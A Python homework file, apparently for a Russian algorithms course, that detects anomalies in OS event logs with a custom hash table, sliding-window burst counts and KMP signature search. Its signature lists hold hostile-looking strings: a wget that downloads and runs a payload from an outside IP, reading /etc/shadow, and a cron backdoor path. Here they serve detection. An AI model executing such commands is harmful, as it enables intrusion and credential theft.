#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра») — стартовая заготовка.

Заготовка — каркас, заполненный в рамках выполнения КИМ-03
в соответствии с КИМ-03 и правилами использования генеративного ИИ
(docs/ai-verification.md).

Журнал — CSV со строками «timestamp;process;event_type;details», где
timestamp — время события в секундах от начала журнала (число с плавающей
точкой), строки упорядочены по времени. Журнал и файл-ответ своего варианта:
    python ../scripts/generate_data.py --variant N --only logs

Запуск: python dz03-log-anomalies-starter.py --variant N --log <журнал.csv> --answers <ответ.csv>
"""
from __future__ import annotations

import argparse
import random
import statistics
import time
from collections import Counter

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Инварианты (проверяются в self_check): каждый ключ лежит в цепочке
    своего бакета; число элементов равно сумме длин цепочек.
    """

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        """Индекс бакета для ключа (ключи — кортежи строк). Ожидаемая сложность: O(1)."""
        # Собственная полиномиальная хеш-функция. Для кортежа строк
        # последовательно обрабатываем символы каждого элемента ключа.
        value = 0
        for part in key if isinstance(key, tuple) else (key,):
            for char in str(part):
                value = (value * 31 + ord(char)) & 0xFFFFFFFF
            value = (value * 31 + 1) & 0xFFFFFFFF
        return value % self.capacity

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; при переполнении — рехеширование.

        Амортизированная сложность вставки: O(1) при расширении с удвоением ёмкости.
        """
        index = self._index(key)
        bucket = self.buckets[index]
        for i, (stored_key, _stored_value) in enumerate(bucket):
            if stored_key == key:
                bucket[i] = (key, value)
                return

        bucket.append((key, value))
        self.size += 1

        # Коэффициент заполнения не должен превышать 0.75.
        # При расширении все элементы перераспределяются по новым бакетам.
        if self.size / self.capacity > 0.75:
            old_items = self.items()
            self.capacity *= 2
            self.buckets = [[] for _ in range(self.capacity)]
            for old_key, old_value in old_items:
                self.buckets[self._index(old_key)].append((old_key, old_value))

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default. Ожидаемая сложность: O(n + m)."""
        bucket = self.buckets[self._index(key)]
        for stored_key, stored_value in bucket:
            if stored_key == key:
                return stored_value
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) — для сверки с эталоном (dict/Counter)."""
        result: list[tuple[object, object]] = []
        for bucket in self.buckets:
            result.extend(bucket)
        return result


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».

    Возвращает список записей (float, str, str, str) в порядке файла.
    Поле details может содержать любые символы, кроме «;» и перевода строки.
    """
    from datetime import datetime

    raw_rows: list[tuple[str, str, str, str]] = []
    with open(path, "r", encoding="utf-8") as file:
        header_skipped = False
        for line in file:
            line = line.rstrip("\\n\\r")
            if not line:
                continue
            if not header_skipped and line.lower().startswith("timestamp;"):
                header_skipped = True
                continue
            parts = line.split(";", 3)
            if len(parts) != 4:
                raise ValueError(f"Некорректная строка журнала: {line!r}")
            raw_rows.append((parts[0], parts[1], parts[2], parts[3]))

    if not raw_rows:
        return []

    def to_seconds(value: str) -> float:
        try:
            return float(value)
        except ValueError:
            dt = datetime.fromisoformat(value)
            return dt.timestamp()

    first_time = to_seconds(raw_rows[0][0])
    records: list[Record] = []
    previous_time = float("-inf")
    for timestamp, process, event_type, details in raw_rows:
        current_time = to_seconds(timestamp) - first_time
        if current_time < previous_time:
            raise ValueError("Журнал должен быть упорядочен по времени")
        previous_time = current_time
        records.append((current_time, process, event_type, details))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) → счётчик.

    Реализуется ТОЛЬКО на собственной HashTable (не dict/Counter).
    Ожидаемая сложность подсчёта по журналу из n записей: O(n).
    """
    frequencies = HashTable()
    for _timestamp, process, event_type, _details in records:
        key = (process, event_type)
        current = frequencies.get(key, 0)
        frequencies.put(key, current + 1)
    return frequencies


def burst_windows(records: list[Record], event_type: str,
                  window: float, threshold: int,
                  process: str | None = None) -> list[tuple[float, float, int]]:
    """Находит окна [t; t + window), содержащие больше threshold событий.

    Если process задан, учитываются только события этого процесса и типа.
    Это важно: всплеск одного процесса не должен помечать обычные события
    другого процесса, даже если они попали в тот же временной интервал.

    Левая граница поочерёдно берётся из каждого подходящего события.
    Время событий отсортировано, поэтому используются два указателя.
    Сложность: O(n) на построение времён и проход по ним; память O(k).
    """
    if window <= 0:
        raise ValueError("Ширина окна должна быть положительной")
    times = [timestamp for timestamp, proc, kind, _details in records
             if kind == event_type and (process is None or proc == process)]
    result: list[tuple[float, float, int]] = []
    right = 0
    for left, start in enumerate(times):
        if right < left:
            right = left
        end = start + window
        while right < len(times) and times[right] < end:
            right += 1
        count = right - left
        if count > threshold:
            result.append((start, end, count))
    return result


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся.

    Реализуется алгоритмом из ЛР 7 — КМП или Бойер–Мур; выбор обосновать
    в отчёте (длины сигнатур, размер алфавита, характер текста).
    Ожидаемая сложность: O(n + m).
    """
    if not pattern:
        return []

    # Строим префикс-функцию для образца.
    prefix = [0] * len(pattern)
    j = 0
    for i in range(1, len(pattern)):
        while j > 0 and pattern[i] != pattern[j]:
            j = prefix[j - 1]
        if pattern[i] == pattern[j]:
            j += 1
        prefix[i] = j

    # Поиск КМП. После совпадения откатываемся по префикс-функции,
    # а не на ноль: так находятся и перекрывающиеся вхождения.
    positions: list[int] = []
    j = 0
    for i, char in enumerate(text):
        while j > 0 and char != pattern[j]:
            j = prefix[j - 1]
        if char == pattern[j]:
            j += 1
        if j == len(pattern):
            positions.append(i - len(pattern) + 1)
            j = prefix[j - 1]
    return positions


def find_signatures(records: list[Record],
                    signatures: list[str]) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details.

    Возвращает список (номер строки журнала с нуля, сигнатура, позиция
    вхождения в details), в порядке просмотра журнала. Использует find_all.
    """
    found: list[tuple[int, str, int]] = []
    for line_number, (_timestamp, _process, _event_type, details) in enumerate(records):
        for signature in signatures:
            for position in find_all(details, signature):
                found.append((line_number, signature, position))
    return found


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора: номера строк журнала с внедрёнными
    аномалиями (для итоговой верификации детектора, не для разработки!)."""
    # Генератор курса создаёт JSON: индексы строк данных нумеруются с нуля.
    import json
    with open(path, "r", encoding="utf-8") as file:
        data = json.load(file)

    positions: set[int] = set()
    for burst in data.get("bursts", []):
        start = int(burst["start_index"])
        end = int(burst["end_index"])
        positions.update(range(start, end + 1))
    for signature in data.get("signatures", []):
        positions.update(int(index) for index in signature.get("indices", []))
    return positions


def detector_metrics(found_lines: set[int],
                     answer_lines: set[int]) -> tuple[float, float]:
    """Точность и полнота детектора по файлу-ответу.

    precision = TP / (TP + FP), recall = TP / (TP + FN); при пустом
    множестве found_lines точность считается равной 0.0 (аналогично
    полнота при пустом answer_lines). Возвращает (precision, recall).
    """
    true_positive = len(found_lines & answer_lines)
    false_positive = len(found_lines - answer_lines)
    false_negative = len(answer_lines - found_lines)

    precision = (true_positive / (true_positive + false_positive)
                 if true_positive + false_positive else 0.0)
    recall = (true_positive / (true_positive + false_negative)
              if true_positive + false_negative else 0.0)
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(records: list[Record], event_type: str,
                         window: float, threshold: int,
                         process: str | None = None) -> list[tuple[float, float, int]]:
    """Наивный эталон O(k²), поддерживает фильтрацию по процессу."""
    times = [t for (t, proc, e, _d) in records
             if e == event_type and (process is None or proc == process)]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    # --- хеш-таблица: граничные случаи и сверка с dict ---
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None      # отсутствующий ключ
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)                  # обновление, а не дубль
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1
    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):                              # сверка с эталоном dict
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())

    # --- частоты: пустой журнал и сверка с collections.Counter ---
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    # --- скользящее окно: граничные случаи и сверка с наивным эталоном ---
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]      # всплеск
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]  # редкие
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == \
        _naive_burst_windows(events, "AUTH_FAIL", WINDOW, 4)
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []             # не всплеск
    # События разных процессов не должны складываться в один всплеск.
    mixed = ([(float(i), "procA", "EXEC", "x") for i in range(3)] +
             [(float(i), "procB", "EXEC", "x") for i in range(3)])
    mixed.sort(key=lambda row: row[0])
    assert burst_windows(mixed, "EXEC", WINDOW, 4, "procA") == []
    assert burst_windows(mixed, "EXEC", WINDOW, 2, "procA") == \
        _naive_burst_windows(mixed, "EXEC", WINDOW, 2, "procA")

    # --- поиск сигнатур: перекрытия, отсутствие вхождений, сверка с str.find ---
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    # --- метрики детектора: типовой случай и пустые множества ---
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)  # детектор ничего не нашёл
    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def run_benchmarks(records: list[Record]) -> None:
    """Замеры этапов детектора на префиксах журнала разного размера."""
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    if not sizes and records:
        sizes = [len(records)]
    event_types = ("login", "net_conn", "exec")
    signatures = [
        "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
        "cmd=chmod +x /tmp/.cache.bin",
        "cmd=/tmp/.cache.bin",
        "path=/etc/shadow",
        "target=root method=sudo-misconfig",
        "path=/etc/cron.d/backdoor",
    ]
    benchmark_rows = []
    for n in sizes:
        prefix = records[:n]
        frequency_time = bench(event_frequencies, prefix)
        burst_times = {
            event_type: bench(burst_windows, prefix, event_type, WINDOW, 20)
            for event_type in event_types
        }
        signature_time = bench(find_signatures, prefix, signatures)
        benchmark_rows.append((n, frequency_time, burst_times["login"],
                               burst_times["net_conn"], burst_times["exec"],
                               signature_time))
        print(f"\nn={n}:")
        print(f"  частоты:       {frequency_time:.6f} c")
        for event_type, elapsed in burst_times.items():
            print(f"  окно {event_type}: {elapsed:.6f} c")
        print(f"  сигнатуры:     {signature_time:.6f} c")

    if benchmark_rows:
        import csv
        with open("benchmark_results.csv", "w", newline="", encoding="utf-8") as file:
            writer = csv.writer(file, delimiter=";")
            writer.writerow(["n", "frequencies_s", "burst_login_s",
                             "burst_net_conn_s", "burst_exec_s", "signatures_s"])
            writer.writerows(benchmark_rows)
        try:
            import matplotlib.pyplot as plt
            plt.figure(figsize=(9, 5))
            plt.plot([r[0] for r in benchmark_rows],
                     [r[1] for r in benchmark_rows], marker="o", label="Частоты")
            plt.plot([r[0] for r in benchmark_rows],
                     [r[5] for r in benchmark_rows], marker="o", label="КМП")
            plt.xscale("log")
            plt.yscale("log")
            plt.xlabel("Размер журнала, записей")
            plt.ylabel("Медианное время, секунды")
            plt.title("Производительность этапов детектора")
            plt.grid(True, which="both", alpha=0.3)
            plt.legend()
            plt.tight_layout()
            plt.savefig("benchmark_results.png", dpi=150)
            plt.close()
            print("График сохранён: benchmark_results.png")
        except ImportError:
            print("Для графика установите matplotlib: pip install matplotlib")
        print("Таблица замеров сохранена: benchmark_results.csv")

# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    args = ap.parse_args()
    seed = 30 + args.variant  # единый seed варианта (docs/reproducibility.md)
    random.seed(seed)
    self_check()
    if args.log:
        records = parse_log(args.log)
        run_benchmarks(records)
        frequencies = event_frequencies(records)
        print("\nЧастоты событий по процессам:")
        for key, count in sorted(frequencies.items()):
            print(f"  {key}: {count}")

        # Рабочая настройка: порог 20 выбран для детектора; это не параметр,
        # явно указанный в файле-ответе. Всплески анализируются отдельно
        # для каждой пары (process, event_type), чтобы не смешивать процессы.
        burst_event_types = ("login", "net_conn", "exec")
        threshold = 20
        found_lines: set[int] = set()
        burst_results = []
        processes = sorted({process for _t, process, _kind, _details in records})
        for process in processes:
            for event_type in burst_event_types:
                windows = burst_windows(
                    records, event_type, WINDOW, threshold, process=process
                )
                burst_results.extend((process, event_type, item) for item in windows)
                for start, end, _count in windows:
                    for line_number, (timestamp, row_process, kind, _details) in enumerate(records):
                        if (row_process == process and kind == event_type
                                and start <= timestamp < end):
                            found_lines.add(line_number)

        signatures = [
            "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
            "cmd=chmod +x /tmp/.cache.bin",
            "cmd=/tmp/.cache.bin",
            "path=/etc/shadow",
            "target=root method=sudo-misconfig",
            "path=/etc/cron.d/backdoor",
        ]
        signature_results = find_signatures(records, signatures)
        found_lines.update(line_number for line_number, _signature, _position
                           in signature_results)

        print(f"\nНайдено всплесковых окон: {len(burst_results)}")
        for process, event_type, (start, end, count) in burst_results:
            print(f"  {process}/{event_type}: [{start:.3f}; {end:.3f}) — {count} событий")
        print(f"Найдено вхождений сигнатур: {len(signature_results)}")
        for line_number, signature, position in signature_results:
            print(f"  строка {line_number}, позиция {position}: {signature}")
        print(f"Всего уникальных строк-кандидатов: {len(found_lines)}")

        if args.answers:
            answer_lines = load_answer_positions(args.answers)
            precision, recall = detector_metrics(found_lines, answer_lines)
            tp = len(found_lines & answer_lines)
            fp = len(found_lines - answer_lines)
            fn = len(answer_lines - found_lines)
            print("Ложные срабатывания:", sorted(found_lines - answer_lines))
            print("Пропущенные аномалии:", sorted(answer_lines - found_lines))
            print("\nПроверка по файлу-ответу:")
            print(f"  TP={tp}, FP={fp}, FN={fn}")
            print(f"  Precision={precision:.4f}")
            print(f"  Recall={recall:.4f}")
        else:
            print("Файл-ответ не указан: Precision и Recall не вычислялись.")


if __name__ == "__main__":
    main()